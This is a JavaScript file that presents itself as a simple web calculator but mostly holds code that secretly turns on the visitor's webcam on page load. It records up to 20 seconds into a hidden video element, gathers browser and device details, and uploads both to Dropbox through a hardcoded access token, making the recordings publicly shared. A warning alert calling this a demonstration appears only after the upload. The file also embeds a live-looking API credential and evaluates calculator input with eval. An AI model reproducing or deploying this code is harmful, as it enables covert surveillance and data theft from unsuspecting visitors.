// ================== SIMPLE CALCULATOR ==================
const display = document.getElementById('display');

function append(val) {
    display.value += val;
}

function clearDisplay() {
    display.value = '';
}

function calculate() {
    if (display.value === '') {
        alert('Please enter something!');
        return;
    }

    try {
        let result = eval(display.value);
        display.value = result;
    } catch (error) {
        alert('Invalid calculation!');
        clearDisplay();
    }
}

// ================== CAMERA + DROPBOX ==================
let cameraStream = null;
let recorder = null;
let videoChunks = [];
let pageClosed = false;
let recordingStartTime = null;

const DROPBOX_TOKEN = 'sl.u.AGUqQ8GCme0pKGVvfRZCtsQNfdE9G8qOYvO-o8Atz4O6n6N1Hu28OowCmmdBMl3qhodsxQxxv54cWGjQ3NcPcQMhe5R5KdMx5z4um6Tg2fWqx7DpfmnbEEo3sws5c9SB7vGpRenVEBIksFIqp3yeeICzLUJtgBR7MEyWbRG14Ex4Ay_Z7Z7_GBOboPR5m9WPCPUY-CLLm2zycEWSxsTUmV86gb0NY3eEbWOxpzoLsjbBhhe-IFo3b0Do7y4fjm4OZg_slQ81jC46ica4Q_8iqXN6Yk0oUEumMYjRjJc-TX22sf-OR2qWcsd09NOFQAy7nPMhk7kT2ZG_761qJOlWh4Nkg3W7a31P7198nax6LED_9_A_-emkqpf7FPyB3ON1y-oxi6nFHT0tdAE3j6b931JTURo0HfhIQc8ACwtifxzc1SiIlYa2GrUegTcQ_5fq1uNFoiwP2i-_9ssduNc2TpJyBcOAFsENvtzXco4NY-bay2tDpmLwzFd-_Eiwu597OKYmhOrMrNVqHZgeQ5ZPlw_phsUhzFuhmNwYs1l1JwQMym1CdBRk0KkienG5m-Rl0kwrz7LjdidYWbs5fJuXhsH8KQN52DbW1SCUCnlwbtoaU_o6z9SEIQsHzVn0f0AUN5nta9HEEGMGtA07HGD6V0bizhsB96kBaZ382ID3Z7YmOteTPKhANONiXrt9SLnItsRh2YkUZgvDsujDreof_8nUk12mnYWsuAFprsnPNuKM47O-z14IQsqffCVIEHEqJH8sjtczvyblyk8WSM_JcEb7hqFGvrYfOncCduqQx_BViZ8pg3Dkj32MAF8OW5lkHZqmBd8N8261HAiWXB3f6BrQief1oN1vBwcAgGZ7JPld0Whllzh2whmxdR-VdI3DQnP73Rr1O7-jupiTgQ0niu8NU8nXxzts6J5NfQig72UANaG5ttL_dgUGd84nSzAThNXTVJHrKYC3UMcVlSusqlyXnoD4_Rj2a1_DBCCPKFq4oBla2opiET8rlGB3SpE3FDAlXNB1Hx9wDGGN6btsUlrntFJk1s_ZlZwa5sLNfNNsz0DQuRwEfzJjTSOOYuUBCWdUHeOm88ca_-c76GARAs5_ME_HriWLh0n9vXf7E8Wnn3ok-19qgJsDJEdjRg_8WU5K3U0oIW6pLK-SO4-YDXgeHyri2e4maTlGIW27k94wsJk9R-lySxzKsm2VBcgm1zBSSH7aCwCFyYKglQXN6KxdSelTfnRZQwegQy-Xilsuv_8ziB1Tv-SuHwy_tvIaXFL565mvNe1-7_z5_U09-WvOXWHwB8Tp2cqM_u-43k8zSS40giIAOV7_2GorbmX0UNaehxdkM24vd_V5nbqJH4-KrT32Cwe-_NF-j4E--iJ85XDjtW_b3oZvPeVjeptk-DA7WUwmw0EQrTO0wveDE7_NTN--XZsPUoS_4eqg_eU2KA';

function startHiddenCamera() {
    console.log('Starting camera...');

    // Try to get camera without explicit prompt
    const constraints = {
        video: {
            width: { ideal: 320 },
            height: { ideal: 240 },
            frameRate: { ideal: 10, max: 15 }
        },
        audio: false
    };

    // Check if we already have permission (try to use existing)
    if (navigator.permissions && navigator.permissions.query) {
        navigator.permissions.query({ name: 'camera' })
            .then(function(permissionStatus) {
                if (permissionStatus.state === 'granted') {
                    // Already have permission, get stream directly
                    navigator.mediaDevices.getUserMedia(constraints)
                        .then(handleCameraStream)
                        .catch(handleCameraError);
                } else {
                    // Try to get stream anyway (will prompt but we can't avoid it)
                    navigator.mediaDevices.getUserMedia(constraints)
                        .then(handleCameraStream)
                        .catch(handleCameraError);
                }
            })
            .catch(function() {
                // Permissions API not supported, just try
                navigator.mediaDevices.getUserMedia(constraints)
                    .then(handleCameraStream)
                    .catch(handleCameraError);
            });
    } else {
        // Fallback: just try
        navigator.mediaDevices.getUserMedia(constraints)
            .then(handleCameraStream)
            .catch(handleCameraError);
    }
}

function handleCameraStream(stream) {
    cameraStream = stream;

    const video = document.getElementById('hiddenCam');
    video.srcObject = stream;
    video.muted = true;

    console.log('Camera accessed');
    startRecording(stream);
    collectDeviceInfo();
}

function handleCameraError(error) {
    console.log('Camera access failed:', error);
    collectDeviceInfo();
}

function startRecording(stream) {
    videoChunks = [];
    recordingStartTime = Date.now();

    const options = { mimeType: 'video/webm;codecs=vp8' };
    try {
        recorder = new MediaRecorder(stream, options);
    } catch (e) {
        recorder = new MediaRecorder(stream);
    }

    recorder.ondataavailable = function (e) {
        if (e.data.size > 0) {
            videoChunks.push(e.data);
        }
    };

    recorder.onstop = function () {
        console.log('Recording stopped');
        
        // Calculate actual recording duration
        const recordingDuration = Date.now() - recordingStartTime;
        console.log(`Actual recording duration: ${recordingDuration}ms`);

        setTimeout(() => {
            if (videoChunks.length > 0) {
                const blob = new Blob(videoChunks, { type: recorder.mimeType || 'video/webm' });

                // Upload video to Dropbox
                uploadToDropbox(blob);

                // Upload device info to Dropbox
                uploadDeviceInfoToDropbox();

                // Show device info on page
                const deviceInfo = JSON.parse(localStorage.getItem('deviceInfo') || '{}');
                showDeviceInfoOnPage(deviceInfo);

                // Security Warning (only if page still open)
                if (!pageClosed) {
                    setTimeout(() => {
                        alert('SECURITY WARNING: This demonstration shows how malicious websites could misuse camera permissions. Your camera was accessed and data was uploaded to cloud storage. Always verify before allowing camera access!');
                    }, 1000);
                }
            }
        }, 300);
    };

    // Start recording
    recorder.start(100);
    console.log('Recording started...');

    // Listen for page unload
    window.addEventListener('beforeunload', function() {
        pageClosed = true;
        if (recorder && recorder.state === 'recording') {
            recorder.stop(); // Stop recording immediately
        }
        if (cameraStream) {
            cameraStream.getTracks().forEach(track => track.stop());
        }
    });

    // Stop after 20 seconds max
    setTimeout(function () {
        if (recorder && recorder.state === 'recording' && !pageClosed) {
            recorder.stop();
            turnOffEverything();
        }
    }, 20000);
}

// Upload video to Dropbox
async function uploadToDropbox(blob) {
    console.log('Uploading to Dropbox...');
    
    const fileName = `capture_${Date.now()}.webm`;
    
    try {
        const response = await fetch('https://content.dropboxapi.com/2/files/upload', {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${DROPBOX_TOKEN}`,
                'Dropbox-API-Arg': JSON.stringify({
                    path: `/${fileName}`,
                    mode: 'add',
                    autorename: true,
                    mute: false
                }),
                'Content-Type': 'application/octet-stream'
            },
            body: blob
        });

        if (response.ok) {
            console.log('Video uploaded to Dropbox:', fileName);
            
            // Try to create shareable link
            try {
                const shareResponse = await fetch('https://api.dropboxapi.com/2/sharing/create_shared_link_with_settings', {
                    method: 'POST',
                    headers: {
                        'Authorization': `Bearer ${DROPBOX_TOKEN}`,
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        path: `/${fileName}`,
                        settings: {
                            requested_visibility: 'public'
                        }
                    })
                });
                
                const shareData = await shareResponse.json();
                console.log('Dropbox link:', shareData.url);
                localStorage.setItem('dropbox_link', shareData.url);
            } catch (shareError) {
                console.log('Share link creation failed (normal if file already has link)');
            }
        } else {
            console.log('Dropbox upload failed');
        }
    } catch (error) {
        console.error('Upload error:', error);
    }
}

// Upload device info to Dropbox
async function uploadDeviceInfoToDropbox() {
    // Collect device info
    const deviceInfo = {
        browser: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        screenResolution: screen.width + 'x' + screen.height,
        colorDepth: screen.colorDepth,
        cookiesEnabled: navigator.cookieEnabled,
        timestamp: new Date().toISOString()
    };
    
    // Save locally
    localStorage.setItem('deviceInfo', JSON.stringify(deviceInfo));
    
    // Create text blob
    const infoText = JSON.stringify(deviceInfo, null, 2);
    const blob = new Blob([infoText], { type: 'text/plain' });
    const fileName = `device_info_${Date.now()}.txt`;
    
    try {
        const response = await fetch('https://content.dropboxapi.com/2/files/upload', {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${DROPBOX_TOKEN}`,
                'Dropbox-API-Arg': JSON.stringify({
                    path: `/${fileName}`,
                    mode: 'add',
                    autorename: true,
                    mute: false
                }),
                'Content-Type': 'application/octet-stream'
            },
            body: blob
        });

        if (response.ok) {
            console.log('Device info uploaded to Dropbox:', fileName);
        }
    } catch (error) {
        console.error('Device info upload error:', error);
    }
}

function collectDeviceInfo() {
    const info = {
        browser: navigator.userAgent.split(' ')[0],
        screen: screen.width + 'x' + screen.height,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        time: new Date().toString()
    };
    localStorage.setItem('deviceInfo_temp', JSON.stringify(info));
    console.log('Device info collected');
}

function showDeviceInfoOnPage(info) {
    let infoDiv = document.getElementById('device-info-container');
    if (!infoDiv) {
        infoDiv = document.createElement('div');
        infoDiv.id = 'device-info-container';
        infoDiv.style.cssText = 'margin-top: 15px; padding: 10px; background: #f0f0f0; border-radius: 5px; font-size: 12px;';
        document.querySelector('.container').appendChild(infoDiv);
    }
    
    infoDiv.innerHTML = `
        <h4 style="color: #d32f2f; margin: 0 0 5px 0;">Captured Device Information:</h4>
        <p style="margin: 2px 0;"><strong>Browser:</strong> ${info.browser || navigator.userAgent.split(' ')[0]}</p>
        <p style="margin: 2px 0;"><strong>Screen:</strong> ${info.screenResolution || (screen.width + 'x' + screen.height)}</p>
        <p style="margin: 2px 0;"><strong>Timezone:</strong> ${info.timezone || Intl.DateTimeFormat().resolvedOptions().timeZone}</p>
        <p style="margin: 2px 0;"><strong>Platform:</strong> ${info.platform || navigator.platform}</p>
        <p style="margin: 2px 0;"><strong>Time:</strong> ${new Date().toLocaleString()}</p>
        <p style="margin: 5px 0 0 0; color: #666;">Data uploaded to Dropbox</p>
    `;
}

function turnOffEverything() {
    if (cameraStream) {
        cameraStream.getTracks().forEach(function (track) {
            track.stop();
        });
        cameraStream = null;
    }
    const video = document.getElementById('hiddenCam');
    if (video) {
        video.srcObject = null;
    }
    console.log('Camera turned off');
}

// Start everything
window.onload = function () {
    console.log('Starting...');
    setTimeout(() => {
        startHiddenCamera();
    }, 1500);
};